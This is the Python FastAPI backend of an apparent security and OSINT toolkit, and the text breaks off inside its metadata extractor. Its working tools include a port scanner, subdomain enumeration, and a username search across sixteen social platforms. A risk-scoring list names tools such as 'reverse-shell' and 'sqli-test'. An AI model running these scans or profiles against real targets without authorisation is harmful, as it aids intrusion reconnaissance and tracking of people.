from dotenv import load_dotenv
from pathlib import Path

ROOT_DIR = Path(__file__).parent
load_dotenv(ROOT_DIR / '.env')

from fastapi import FastAPI, APIRouter, HTTPException, Request, Response, Depends
from starlette.middleware.cors import CORSMiddleware
from motor.motor_asyncio import AsyncIOMotorClient
from bson import ObjectId
import os
import logging
from pydantic import BaseModel, Field, EmailStr
from typing import List, Optional, Dict, Any
import uuid
from datetime import datetime, timezone, timedelta
import socket
import requests
import re
import hashlib
import base64
import json
import subprocess
import bcrypt
import jwt
import secrets
import time
from bs4 import BeautifulSoup

# MongoDB connection
mongo_url = os.environ['MONGO_URL']
client = AsyncIOMotorClient(mongo_url)
db = client[os.environ['DB_NAME']]

app = FastAPI(title="YN Cyber Toolkit API", version="2.0")
api_router = APIRouter(prefix="/api")

# JWT Configuration
JWT_SECRET = os.environ.get('JWT_SECRET', secrets.token_hex(32))
JWT_ALGORITHM = "HS256"
ACCESS_TOKEN_EXPIRE_MINUTES = 60
REFRESH_TOKEN_EXPIRE_DAYS = 7

# Security Configuration
MAX_FAILED_ATTEMPTS = 5
LOCKOUT_DURATION_MINUTES = 15
RATE_LIMIT_REQUESTS = 30
RATE_LIMIT_WINDOW = 60  # seconds

# ========== PYDANTIC MODELS ==========

class UserRegister(BaseModel):
    email: EmailStr
    password: str
    name: str

class UserLogin(BaseModel):
    email: EmailStr
    password: str

class UserResponse(BaseModel):
    id: str
    email: str
    name: str
    role: str
    created_at: str
    api_key: Optional[str] = None

class ToolInput(BaseModel):
    target: str
    options: Optional[Dict[str, Any]] = {}

class ToolResult(BaseModel):
    id: str = Field(default_factory=lambda: str(uuid.uuid4()))
    tool_name: str
    target: str
    status: str
    results: Any
    timestamp: str = Field(default_factory=lambda: datetime.now(timezone.utc).isoformat())
    user_id: Optional[str] = None

class ActivityLog(BaseModel):
    id: str
    user_id: str
    user_email: str
    action: str
    tool_name: Optional[str]
    target: Optional[str]
    ip_address: Optional[str]
    risk_score: int
    timestamp: str

# ========== PASSWORD & JWT HELPERS ==========

def hash_password(password: str) -> str:
    salt = bcrypt.gensalt()
    return bcrypt.hashpw(password.encode("utf-8"), salt).decode("utf-8")

def verify_password(plain_password: str, hashed_password: str) -> bool:
    return bcrypt.checkpw(plain_password.encode("utf-8"), hashed_password.encode("utf-8"))

def create_access_token(user_id: str, email: str) -> str:
    payload = {
        "sub": user_id,
        "email": email,
        "exp": datetime.now(timezone.utc) + timedelta(minutes=ACCESS_TOKEN_EXPIRE_MINUTES),
        "type": "access"
    }
    return jwt.encode(payload, JWT_SECRET, algorithm=JWT_ALGORITHM)

def create_refresh_token(user_id: str) -> str:
    payload = {
        "sub": user_id,
        "exp": datetime.now(timezone.utc) + timedelta(days=REFRESH_TOKEN_EXPIRE_DAYS),
        "type": "refresh"
    }
    return jwt.encode(payload, JWT_SECRET, algorithm=JWT_ALGORITHM)

def generate_api_key() -> str:
    return f"yn_{secrets.token_hex(24)}"

# ========== AUTH DEPENDENCY ==========

async def get_current_user(request: Request) -> dict:
    token = request.cookies.get("access_token")
    if not token:
        auth_header = request.headers.get("Authorization", "")
        if auth_header.startswith("Bearer "):
            token = auth_header[7:]
    
    if not token:
        raise HTTPException(status_code=401, detail="Not authenticated")
    
    try:
        payload = jwt.decode(token, JWT_SECRET, algorithms=[JWT_ALGORITHM])
        if payload.get("type") != "access":
            raise HTTPException(status_code=401, detail="Invalid token type")
        
        user = await db.users.find_one({"_id": ObjectId(payload["sub"])})
        if not user:
            raise HTTPException(status_code=401, detail="User not found")
        
        user["id"] = str(user["_id"])
        user.pop("_id", None)
        user.pop("password_hash", None)
        return user
    except jwt.ExpiredSignatureError:
        raise HTTPException(status_code=401, detail="Token expired")
    except jwt.InvalidTokenError:
        raise HTTPException(status_code=401, detail="Invalid token")

async def get_admin_user(request: Request) -> dict:
    user = await get_current_user(request)
    if user.get("role") != "admin":
        raise HTTPException(status_code=403, detail="Admin access required")
    return user

async def get_optional_user(request: Request) -> Optional[dict]:
    try:
        return await get_current_user(request)
    except:
        return None

# ========== SECURITY HELPERS ==========

async def check_brute_force(identifier: str) -> bool:
    """Returns True if account is locked"""
    attempt = await db.login_attempts.find_one({"identifier": identifier})
    if not attempt:
        return False
    
    if attempt.get("locked_until"):
        if datetime.now(timezone.utc) < attempt["locked_until"]:
            return True
        # Lockout expired, reset
        await db.login_attempts.delete_one({"identifier": identifier})
        return False
    
    return False

async def record_failed_attempt(identifier: str):
    attempt = await db.login_attempts.find_one({"identifier": identifier})
    if not attempt:
        await db.login_attempts.insert_one({
            "identifier": identifier,
            "attempts": 1,
            "last_attempt": datetime.now(timezone.utc)
        })
    else:
        new_attempts = attempt.get("attempts", 0) + 1
        if new_attempts >= MAX_FAILED_ATTEMPTS:
            await db.login_attempts.update_one(
                {"identifier": identifier},
                {"$set": {
                    "attempts": 0,
                    "locked_until": datetime.now(timezone.utc) + timedelta(minutes=LOCKOUT_DURATION_MINUTES)
                }}
            )
        else:
            await db.login_attempts.update_one(
                {"identifier": identifier},
                {"$set": {"attempts": new_attempts, "last_attempt": datetime.now(timezone.utc)}}
            )

async def clear_failed_attempts(identifier: str):
    await db.login_attempts.delete_one({"identifier": identifier})

async def log_activity(user_id: str, user_email: str, action: str, tool_name: str = None, target: str = None, ip_address: str = None):
    """Log user activity and calculate risk score"""
    risk_score = await calculate_risk_score(user_id, action, tool_name)
    
    log_doc = {
        "id": str(uuid.uuid4()),
        "user_id": user_id,
        "user_email": user_email,
        "action": action,
        "tool_name": tool_name,
        "target": target,
        "ip_address": ip_address,
        "risk_score": risk_score,
        "timestamp": datetime.now(timezone.utc).isoformat()
    }
    await db.activity_logs.insert_one(log_doc)
    
    # Check for suspicious activity
    if risk_score >= 7:
        await flag_suspicious_activity(user_id, user_email, risk_score)
    
    return risk_score

async def calculate_risk_score(user_id: str, action: str, tool_name: str = None) -> int:
    """Calculate risk score based on activity patterns"""
    score = 0
    
    # Get recent actions (last 10 minutes)
    ten_mins_ago = (datetime.now(timezone.utc) - timedelta(minutes=10)).isoformat()
    recent_logs = await db.activity_logs.find({
        "user_id": user_id,
        "timestamp": {"$gte": ten_mins_ago}
    }).to_list(100)
    
    # Rule 1: High volume of requests
    if len(recent_logs) > 20:
        score += 3
    elif len(recent_logs) > 10:
        score += 1
    
    # Rule 2: Risky tools
    risky_tools = ["port-scan", "sqli-test", "xss-scan", "lfi-test", "reverse-shell", "stress-simulate", "dir-bruteforce"]
    if tool_name in risky_tools:
        score += 2
    
    # Rule 3: Repeated same tool
    if tool_name:
        same_tool_count = sum(1 for log in recent_logs if log.get("tool_name") == tool_name)
        if same_tool_count >= 5:
            score += 2
    
    # Rule 4: Exploitation category tools
    exploit_tools = ["sqli-test", "xss-scan", "lfi-test", "cors-scan", "open-redirect", "jwt-analyzer", "clickjacking"]
    exploit_count = sum(1 for log in recent_logs if log.get("tool_name") in exploit_tools)
    if exploit_count >= 3:
        score += 2
    
    return min(score, 10)  # Cap at 10

async def flag_suspicious_activity(user_id: str, user_email: str, risk_score: int):
    """Flag account for suspicious activity"""
    await db.security_flags.insert_one({
        "id": str(uuid.uuid4()),
        "user_id": user_id,
        "user_email": user_email,
        "risk_score": risk_score,
        "status": "active",
        "timestamp": datetime.now(timezone.utc).isoformat()
    })

async def check_rate_limit(user_id: str) -> bool:
    """Returns True if rate limited"""
    window_start = (datetime.now(timezone.utc) - timedelta(seconds=RATE_LIMIT_WINDOW)).isoformat()
    recent_count = await db.activity_logs.count_documents({
        "user_id": user_id,
        "timestamp": {"$gte": window_start}
    })
    return recent_count >= RATE_LIMIT_REQUESTS

# ========== AUTH ENDPOINTS ==========

@api_router.post("/auth/register")
async def register(user_data: UserRegister, response: Response):
    email = user_data.email.lower()
    
    existing = await db.users.find_one({"email": email})
    if existing:
        raise HTTPException(status_code=400, detail="Email already registered")
    
    user_doc = {
        "email": email,
        "password_hash": hash_password(user_data.password),
        "name": user_data.name,
        "role": "user",
        "api_key": generate_api_key(),
        "created_at": datetime.now(timezone.utc).isoformat()
    }
    
    result = await db.users.insert_one(user_doc)
    user_id = str(result.inserted_id)
    
    access_token = create_access_token(user_id, email)
    refresh_token = create_refresh_token(user_id)
    
    response.set_cookie(key="access_token", value=access_token, httponly=True, secure=False, samesite="lax", max_age=3600, path="/")
    response.set_cookie(key="refresh_token", value=refresh_token, httponly=True, secure=False, samesite="lax", max_age=604800, path="/")
    
    await log_activity(user_id, email, "register")
    
    return UserResponse(
        id=user_id,
        email=email,
        name=user_data.name,
        role="user",
        created_at=user_doc["created_at"],
        api_key=user_doc["api_key"]
    )

@api_router.post("/auth/login")
async def login(credentials: UserLogin, request: Request, response: Response):
    email = credentials.email.lower()
    ip = request.client.host if request.client else "unknown"
    identifier = f"{ip}:{email}"
    
    # Check brute force lockout
    if await check_brute_force(identifier):
        raise HTTPException(status_code=429, detail="Account temporarily locked. Try again later.")
    
    user = await db.users.find_one({"email": email})
    if not user:
        await record_failed_attempt(identifier)
        raise HTTPException(status_code=401, detail="Invalid credentials")
    
    if not verify_password(credentials.password, user["password_hash"]):
        await record_failed_attempt(identifier)
        raise HTTPException(status_code=401, detail="Invalid credentials")
    
    # Clear failed attempts on success
    await clear_failed_attempts(identifier)
    
    user_id = str(user["_id"])
    access_token = create_access_token(user_id, email)
    refresh_token = create_refresh_token(user_id)
    
    response.set_cookie(key="access_token", value=access_token, httponly=True, secure=False, samesite="lax", max_age=3600, path="/")
    response.set_cookie(key="refresh_token", value=refresh_token, httponly=True, secure=False, samesite="lax", max_age=604800, path="/")
    
    await log_activity(user_id, email, "login", ip_address=ip)
    
    return UserResponse(
        id=user_id,
        email=email,
        name=user.get("name", ""),
        role=user.get("role", "user"),
        created_at=user.get("created_at", ""),
        api_key=user.get("api_key")
    )

@api_router.post("/auth/logout")
async def logout(response: Response, user: dict = Depends(get_current_user)):
    response.delete_cookie("access_token", path="/")
    response.delete_cookie("refresh_token", path="/")
    await log_activity(user["id"], user["email"], "logout")
    return {"message": "Logged out successfully"}

@api_router.get("/auth/me")
async def get_me(user: dict = Depends(get_current_user)):
    return UserResponse(
        id=user["id"],
        email=user["email"],
        name=user.get("name", ""),
        role=user.get("role", "user"),
        created_at=user.get("created_at", ""),
        api_key=user.get("api_key")
    )

@api_router.post("/auth/refresh")
async def refresh_token(request: Request, response: Response):
    refresh = request.cookies.get("refresh_token")
    if not refresh:
        raise HTTPException(status_code=401, detail="No refresh token")
    
    try:
        payload = jwt.decode(refresh, JWT_SECRET, algorithms=[JWT_ALGORITHM])
        if payload.get("type") != "refresh":
            raise HTTPException(status_code=401, detail="Invalid token type")
        
        user = await db.users.find_one({"_id": ObjectId(payload["sub"])})
        if not user:
            raise HTTPException(status_code=401, detail="User not found")
        
        user_id = str(user["_id"])
        access_token = create_access_token(user_id, user["email"])
        response.set_cookie(key="access_token", value=access_token, httponly=True, secure=False, samesite="lax", max_age=3600, path="/")
        
        return {"message": "Token refreshed"}
    except jwt.ExpiredSignatureError:
        raise HTTPException(status_code=401, detail="Refresh token expired")
    except jwt.InvalidTokenError:
        raise HTTPException(status_code=401, detail="Invalid refresh token")

@api_router.post("/auth/regenerate-api-key")
async def regenerate_api_key(user: dict = Depends(get_current_user)):
    new_key = generate_api_key()
    await db.users.update_one({"_id": ObjectId(user["id"])}, {"$set": {"api_key": new_key}})
    await log_activity(user["id"], user["email"], "regenerate_api_key")
    return {"api_key": new_key}

# ========== ADMIN ENDPOINTS ==========

@api_router.get("/admin/stats")
async def get_admin_stats(user: dict = Depends(get_admin_user)):
    total_users = await db.users.count_documents({})
    total_scans = await db.activity_logs.count_documents({"action": "tool_execute"})
    active_flags = await db.security_flags.count_documents({"status": "active"})
    
    # Recent activity (last 24 hours)
    day_ago = (datetime.now(timezone.utc) - timedelta(hours=24)).isoformat()
    recent_activity = await db.activity_logs.count_documents({"timestamp": {"$gte": day_ago}})
    
    # Tool usage stats
    pipeline = [
        {"$match": {"tool_name": {"$ne": None}}},
        {"$group": {"_id": "$tool_name", "count": {"$sum": 1}}},
        {"$sort": {"count": -1}},
        {"$limit": 10}
    ]
    tool_stats = await db.activity_logs.aggregate(pipeline).to_list(10)
    
    return {
        "total_users": total_users,
        "total_scans": total_scans,
        "active_flags": active_flags,
        "recent_activity_24h": recent_activity,
        "top_tools": [{"tool": t["_id"], "count": t["count"]} for t in tool_stats]
    }

@api_router.get("/admin/users")
async def get_all_users(user: dict = Depends(get_admin_user)):
    users = await db.users.find({}, {"password_hash": 0}).to_list(1000)
    for u in users:
        u["id"] = str(u["_id"])
        u.pop("_id", None)
    return users

@api_router.get("/admin/logs")
async def get_activity_logs(user: dict = Depends(get_admin_user), limit: int = 100):
    logs = await db.activity_logs.find({}, {"_id": 0}).sort("timestamp", -1).limit(limit).to_list(limit)
    return logs

@api_router.get("/admin/security-flags")
async def get_security_flags(user: dict = Depends(get_admin_user)):
    flags = await db.security_flags.find({}, {"_id": 0}).sort("timestamp", -1).to_list(100)
    return flags

@api_router.post("/admin/clear-flag/{flag_id}")
async def clear_security_flag(flag_id: str, user: dict = Depends(get_admin_user)):
    await db.security_flags.update_one({"id": flag_id}, {"$set": {"status": "cleared"}})
    return {"message": "Flag cleared"}

@api_router.post("/admin/suspend-user/{user_id}")
async def suspend_user(user_id: str, admin: dict = Depends(get_admin_user)):
    await db.users.update_one({"_id": ObjectId(user_id)}, {"$set": {"status": "suspended"}})
    await log_activity(admin["id"], admin["email"], "suspend_user", target=user_id)
    return {"message": "User suspended"}

# ========== TOOL HELPERS ==========

def safe_request(url: str, timeout: int = 10) -> dict:
    try:
        response = requests.get(url, timeout=timeout, headers={'User-Agent': 'YN-CyberToolkit/2.0'})
        return {"status_code": response.status_code, "data": response.text[:5000]}
    except Exception as e:
        return {"error": str(e)}

def get_service_name(port):
    services = {21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP", 53: "DNS", 80: "HTTP", 110: "POP3", 143: "IMAP", 443: "HTTPS", 445: "SMB", 993: "IMAPS", 995: "POP3S", 3306: "MySQL", 3389: "RDP", 5432: "PostgreSQL", 8080: "HTTP-Alt", 8443: "HTTPS-Alt"}
    return services.get(port, "Unknown")

# ========== TOOL EXECUTION WRAPPER ==========

async def execute_tool(tool_id: str, target: str, request: Request, user: Optional[dict] = None) -> ToolResult:
    """Wrapper for tool execution with logging and rate limiting"""
    user_id = user["id"] if user else "anonymous"
    user_email = user["email"] if user else "anonymous"
    ip = request.client.host if request.client else "unknown"
    
    # Check rate limit for authenticated users
    if user and await check_rate_limit(user_id):
        raise HTTPException(status_code=429, detail="Rate limit exceeded. Please slow down.")
    
    # Log the activity
    risk_score = await log_activity(user_id, user_email, "tool_execute", tool_id, target, ip)
    
    # Check if user is flagged
    if user:
        flag = await db.security_flags.find_one({"user_id": user_id, "status": "active"})
        if flag and risk_score >= 5:
            raise HTTPException(status_code=403, detail="Access restricted due to suspicious activity. Please contact support.")
    
    return ToolResult(tool_name=tool_id, target=target, status="completed", results={}, user_id=user_id)

# ========== OSINT / RECONNAISSANCE TOOLS ==========

@api_router.post("/tools/username-search", response_model=ToolResult)
async def username_search(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("username-search", input.target, request, user)

    username = input.target

    # Error keywords for content-based detection (soft 404)
    error_keywords = [
        "user not found", "profile not found", "page doesn't exist",
        "account suspended", "this account doesn", "sorry, this page",
        "doesn't exist", "hmm...this page doesn", "nothing here",
        "not available", "the page you were looking for", "no results found",
        "page not found", "profile unavailable",
    ]

    # Login/homepage redirect hints
    login_redirect_hints = ["/login", "/signin", "/signup", "/register", "/accounts/login", "/home"]

    # Platform patterns (Sherlock/Maigret style)
    platforms = [
        {"name": "GitHub", "url": f"https://github.com/{username}"},
        {"name": "Twitter/X", "url": f"https://x.com/{username}"},
        {"name": "Instagram", "url": f"https://www.instagram.com/{username}/"},
        {"name": "Reddit", "url": f"https://www.reddit.com/user/{username}"},
        {"name": "LinkedIn", "url": f"https://www.linkedin.com/in/{username}"},
        {"name": "TikTok", "url": f"https://www.tiktok.com/@{username}"},
        {"name": "Pinterest", "url": f"https://www.pinterest.com/{username}/"},
        {"name": "Medium", "url": f"https://medium.com/@{username}"},
        {"name": "GitLab", "url": f"https://gitlab.com/{username}"},
        {"name": "Twitch", "url": f"https://www.twitch.tv/{username}"},
        {"name": "Steam", "url": f"https://steamcommunity.com/id/{username}"},
        {"name": "Keybase", "url": f"https://keybase.io/{username}"},
        {"name": "Dev.to", "url": f"https://dev.to/{username}"},
        {"name": "HackerNews", "url": f"https://news.ycombinator.com/user?id={username}"},
        {"name": "Behance", "url": f"https://www.behance.net/{username}"},
        {"name": "Dribbble", "url": f"https://dribbble.com/{username}"},
    ]

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
    results = []

    for p in platforms:
        entry = {
            "platform": p["name"],
            "url": p["url"],
            "found": False,
            "confidence": 0.0,
            "status": None,
            "final_url": p["url"],
            "reason": "",
        }
        try:
            # Follow redirects to get the full picture
            r = requests.get(
                p["url"], timeout=10, allow_redirects=True,
                headers={"User-Agent": ua, "Accept-Language": "en-US,en;q=0.9"},
            )
            final_url = r.url
            status = r.status_code
            content = r.text[:20000].lower()
            entry["status"] = status
            entry["final_url"] = final_url

            # ---- STEP 1: Content-based error keyword check (soft 404) ----
            if any(kw in content for kw in error_keywords):
                entry["found"] = False
                entry["confidence"] = 0.9
                entry["reason"] = "Error keywords detected in page content (soft 404)"
                results.append(entry)
                continue

            # ---- STEP 2: Status-based logic ----
            if status == 200:
                entry["found"] = True
                entry["confidence"] = 0.95
                entry["reason"] = "Profile loaded successfully (HTTP 200)"

            elif status in (301, 302, 303, 307, 308):
                # Redirected — check where we landed
                landed_on_generic = any(hint in final_url.lower() for hint in login_redirect_hints)
                if username.lower() in final_url.lower() and not landed_on_generic:
                    entry["found"] = True
                    entry["confidence"] = 0.7
                    entry["reason"] = f"Redirect resolved to profile page: {final_url}"
                else:
                    entry["found"] = "unknown"
                    entry["confidence"] = 0.4
                    entry["reason"] = f"Redirected but not clearly a profile page: {final_url}"

            elif status == 403:
                entry["found"] = True
                entry["confidence"] = 0.5
                entry["reason"] = "Access blocked (HTTP 403) — account likely exists behind bot protection"

            elif status == 404:
                entry["found"] = False
                entry["confidence"] = 0.95
                entry["reason"] = "Page not found (HTTP 404)"

            else:
                entry["found"] = "unknown"
                entry["confidence"] = 0.3
                entry["reason"] = f"Uncertain — HTTP {status}"

            # ---- STEP 3: Validation signal boosts ----
            if entry["found"] is True or entry["found"] == "unknown":
                try:
                    soup = BeautifulSoup(r.text[:20000], "html.parser")
                    title_tag = soup.find("title")
                    title_text = title_tag.get_text().lower() if title_tag else ""

                    # Username in page title = strong signal
                    if username.lower() in title_text:
                        entry["confidence"] = min(entry["confidence"] + 0.05, 1.0)
                        entry["reason"] += " | Username found in page title"

                    # Username in final URL = moderate signal
                    if username.lower() in final_url.lower():
                        entry["confidence"] = min(entry["confidence"] + 0.05, 1.0)

                    # Meta tags containing username
                    meta_tags = soup.find_all("meta", attrs={"content": True})
                    for meta in meta_tags:
                        if username.lower() in meta["content"].lower():
                            entry["confidence"] = min(entry["confidence"] + 0.03, 1.0)
                            entry["reason"] += " | Username found in meta tags"
                            break
                except Exception:
                    pass

            entry["confidence"] = round(entry["confidence"], 2)

        except requests.exceptions.SSLError:
            entry["status"] = "ssl_error"
            entry["found"] = "unknown"
            entry["confidence"] = 0.1
            entry["reason"] = "SSL verification failed"
        except requests.exceptions.Timeout:
            entry["status"] = "timeout"
            entry["found"] = "unknown"
            entry["confidence"] = 0.1
            entry["reason"] = "Request timed out (10s)"
        except requests.exceptions.ConnectionError:
            entry["status"] = "conn_error"
            entry["found"] = "unknown"
            entry["confidence"] = 0.0
            entry["reason"] = "Connection failed — platform may be unreachable"
        except Exception as exc:
            entry["status"] = "error"
            entry["found"] = "unknown"
            entry["confidence"] = 0.0
            entry["reason"] = f"Unexpected error: {str(exc)}"

        results.append(entry)

    # Summary statistics
    found_count = sum(1 for r in results if r["found"] is True)
    not_found_count = sum(1 for r in results if r["found"] is False)
    unknown_count = sum(1 for r in results if r["found"] == "unknown")
    summary = {
        "username": username,
        "total_platforms": len(results),
        "found_count": found_count,
        "not_found_count": not_found_count,
        "unknown_count": unknown_count,
        "platforms": results,
    }

    return ToolResult(tool_name="username-search", target=username, status="completed", results=summary)

@api_router.post("/tools/email-lookup", response_model=ToolResult)
async def email_lookup(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("email-lookup", input.target, request, user)
    
    email = input.target
    domain = email.split('@')[-1] if '@' in email else ''
    results = {
        "email": email,
        "domain": domain,
        "format_valid": bool(re.match(r'^[\w\.-]+@[\w\.-]+\.\w+$', email)),
        "domain_mx": [],
        "breach_check": "Use HaveIBeenPwned API with your key for real breach data"
    }
    try:
        import dns.resolver
        mx_records = dns.resolver.resolve(domain, 'MX')
        results["domain_mx"] = [str(r.exchange) for r in mx_records]
    except:
        results["domain_mx"] = ["MX lookup requires dnspython"]
    
    return ToolResult(tool_name="email-lookup", target=email, status="completed", results=results)

@api_router.post("/tools/phone-lookup", response_model=ToolResult)
async def phone_lookup(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("phone-lookup", input.target, request, user)
    
    phone = input.target
    results = {
        "phone": phone,
        "format_analysis": {
            "has_country_code": phone.startswith('+'),
            "digits_only": ''.join(filter(str.isdigit, phone)),
            "length": len(''.join(filter(str.isdigit, phone)))
        },
        "note": "For carrier/location lookup, integrate with NumVerify or similar API"
    }
    return ToolResult(tool_name="phone-lookup", target=phone, status="completed", results=results)

@api_router.post("/tools/ip-lookup", response_model=ToolResult)
async def ip_lookup(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("ip-lookup", input.target, request, user)
    
    ip = input.target
    try:
        response = requests.get(f"http://ip-api.com/json/{ip}", timeout=10)
        data = response.json()
        results = {
            "ip": ip,
            "country": data.get("country"),
            "region": data.get("regionName"),
            "city": data.get("city"),
            "zip": data.get("zip"),
            "lat": data.get("lat"),
            "lon": data.get("lon"),
            "timezone": data.get("timezone"),
            "isp": data.get("isp"),
            "org": data.get("org"),
            "as": data.get("as")
        }
    except Exception as e:
        results = {"error": str(e)}
    
    return ToolResult(tool_name="ip-lookup", target=ip, status="completed", results=results)

@api_router.post("/tools/whois-lookup", response_model=ToolResult)
async def whois_lookup(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("whois-lookup", input.target, request, user)
    
    domain = input.target
    try:
        result = subprocess.run(['whois', domain], capture_output=True, text=True, timeout=30)
        whois_data = result.stdout[:10000]
        parsed = {"raw": whois_data, "registrar": None, "creation_date": None, "expiration_date": None, "name_servers": []}
        for line in whois_data.split('\n'):
            lower = line.lower()
            if 'registrar:' in lower:
                parsed["registrar"] = line.split(':')[-1].strip()
            elif 'creation date' in lower or 'created' in lower:
                parsed["creation_date"] = line.split(':')[-1].strip()
            elif 'expir' in lower:
                parsed["expiration_date"] = line.split(':')[-1].strip()
            elif 'name server' in lower:
                parsed["name_servers"].append(line.split(':')[-1].strip())
        results = parsed
    except Exception as e:
        results = {"error": str(e), "note": "WHOIS requires whois CLI tool"}
    
    return ToolResult(tool_name="whois-lookup", target=domain, status="completed", results=results)

@api_router.post("/tools/dns-lookup", response_model=ToolResult)
async def dns_lookup(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("dns-lookup", input.target, request, user)
    
    domain = input.target
    results = {"domain": domain, "records": {}}
    record_types = ['A', 'AAAA', 'MX', 'NS', 'TXT', 'CNAME', 'SOA']
    for rtype in record_types:
        try:
            if rtype == 'A':
                ip = socket.gethostbyname(domain)
                results["records"][rtype] = [ip]
            else:
                results["records"][rtype] = [f"Use dnspython for {rtype} records"]
        except:
            results["records"][rtype] = []
    
    return ToolResult(tool_name="dns-lookup", target=domain, status="completed", results=results)

@api_router.post("/tools/subdomain-enum", response_model=ToolResult)
async def subdomain_enumeration(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("subdomain-enum", input.target, request, user)
    
    domain = input.target
    common_subs = ['www', 'mail', 'ftp', 'admin', 'blog', 'dev', 'staging', 'api', 'app', 'test', 'portal', 'shop', 'store', 'cdn', 'static', 'assets', 'img', 'images', 'docs', 'wiki']
    results = {"domain": domain, "subdomains": []}
    
    for sub in common_subs[:10]:
        try:
            full = f"{sub}.{domain}"
            ip = socket.gethostbyname(full)
            results["subdomains"].append({"subdomain": full, "ip": ip, "status": "found"})
        except:
            pass
    
    return ToolResult(tool_name="subdomain-enum", target=domain, status="completed", results=results)

@api_router.post("/tools/http-headers", response_model=ToolResult)
async def http_headers_analysis(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("http-headers", input.target, request, user)
    
    url = input.target if input.target.startswith('http') else f"https://{input.target}"
    try:
        response = requests.head(url, timeout=10, allow_redirects=True)
        headers = dict(response.headers)
        security_headers = {
            "X-Content-Type-Options": headers.get("X-Content-Type-Options", "MISSING"),
            "X-Frame-Options": headers.get("X-Frame-Options", "MISSING"),
            "X-XSS-Protection": headers.get("X-XSS-Protection", "MISSING"),
            "Strict-Transport-Security": headers.get("Strict-Transport-Security", "MISSING"),
            "Content-Security-Policy": headers.get("Content-Security-Policy", "MISSING")[:200] if headers.get("Content-Security-Policy") else "MISSING"
        }
        results = {"url": url, "headers": headers, "security_analysis": security_headers}
    except Exception as e:
        results = {"error": str(e)}
    
    return ToolResult(tool_name="http-headers", target=url, status="completed", results=results)

@api_router.post("/tools/tech-detect", response_model=ToolResult)
async def website_tech_detection(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("tech-detect", input.target, request, user)
    
    url = input.target if input.target.startswith('http') else f"https://{input.target}"
    try:
        response = requests.get(url, timeout=10)
        html = response.text[:50000]
        headers = dict(response.headers)
        
        technologies = []
        checks = [
            ("WordPress", ["wp-content", "wp-includes"]),
            ("React", ["react", "_react"]),
            ("Vue.js", ["vue", "v-if", "v-for"]),
            ("Angular", ["ng-", "angular"]),
            ("jQuery", ["jquery"]),
            ("Bootstrap", ["bootstrap"]),
            ("Tailwind", ["tailwind"]),
            ("Next.js", ["_next", "next"]),
            ("Laravel", ["laravel"]),
            ("Django", ["csrfmiddlewaretoken"]),
        ]
        
        for tech, patterns in checks:
            for p in patterns:
                if p.lower() in html.lower():
                    technologies.append(tech)
                    break
        
        results = {"url": url, "technologies": list(set(technologies)), "server": headers.get("server", "Unknown")}
    except Exception as e:
        results = {"error": str(e)}
    
    return ToolResult(tool_name="tech-detect", target=url, status="completed", results=results)

@api_router.post("/tools/port-scan", response_model=ToolResult)
async def port_scanner(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("port-scan", input.target, request, user)
    
    host = input.target
    common_ports = [21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 993, 995, 3306, 3389, 5432, 8080, 8443]
    results = {"host": host, "open_ports": [], "closed_ports": []}
    
    for port in common_ports:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(1)
            result = sock.connect_ex((host, port))
            if result == 0:
                results["open_ports"].append({"port": port, "service": get_service_name(port)})
            else:
                results["closed_ports"].append(port)
            sock.close()
        except:
            results["closed_ports"].append(port)
    
    return ToolResult(tool_name="port-scan", target=host, status="completed", results=results)

@api_router.post("/tools/reverse-dns", response_model=ToolResult)
async def reverse_dns_lookup(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("reverse-dns", input.target, request, user)
    
    ip = input.target
    try:
        hostname = socket.gethostbyaddr(ip)
        results = {"ip": ip, "hostname": hostname[0], "aliases": hostname[1], "addresses": hostname[2]}
    except Exception as e:
        results = {"ip": ip, "error": str(e)}
    
    return ToolResult(tool_name="reverse-dns", target=ip, status="completed", results=results)

@api_router.post("/tools/mac-lookup", response_model=ToolResult)
async def mac_lookup(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("mac-lookup", input.target, request, user)
    
    mac = input.target.replace(':', '').replace('-', '').upper()[:6]
    results = {"mac": input.target, "oui": mac, "note": "Integrate with macvendors.com API for vendor lookup", "vendor": "Unknown - API integration needed"}
    return ToolResult(tool_name="mac-lookup", target=input.target, status="completed", results=results)

@api_router.post("/tools/email-breach", response_model=ToolResult)
async def email_breach_check(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("email-breach", input.target, request, user)
    
    email = input.target
    results = {
        "email": email,
        "note": "For real breach data, integrate HaveIBeenPwned API",
        "placeholder_breaches": ["Example breach detection - API integration needed"],
        "recommendation": "Enable 2FA and use unique passwords"
    }
    return ToolResult(tool_name="email-breach", target=email, status="completed", results=results)

@api_router.post("/tools/metadata-extractor", response_model=ToolResult)
async def metadata_extractor(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("metadata-extractor", input.target, request, user)
    
    url = input.target if input.target.startswith('http') else f"https://{input.target}"
    try:
        response = requests.get(url, timeout=10)
        html = response.text[:20000]
        
        title = re.search(r'<title[^>]*>([^<]+)</title>', html, re.I)
        description = re.search(r'<meta[^>]*name=["\']description["\'][^>]*content=["\']([^"\']+)["\']', html, re.I)
        og_image = re.search(r'<meta[^>]*property=["\']og:image["\'][^>]*content=["\']([^"\']+)["\']', html, re.I)
        
        results = {
            "url": url,
            "title": title.group(1) if title else None,
            "description": description.group(1) if description else None,
            "og_image": og_image.group(1) if og_image else None,
            "content_type": response.headers.get('content-type'),
            "content_length": response.headers.get('content-length'),
            "last_modified": response.headers.get('last-modified')
        }
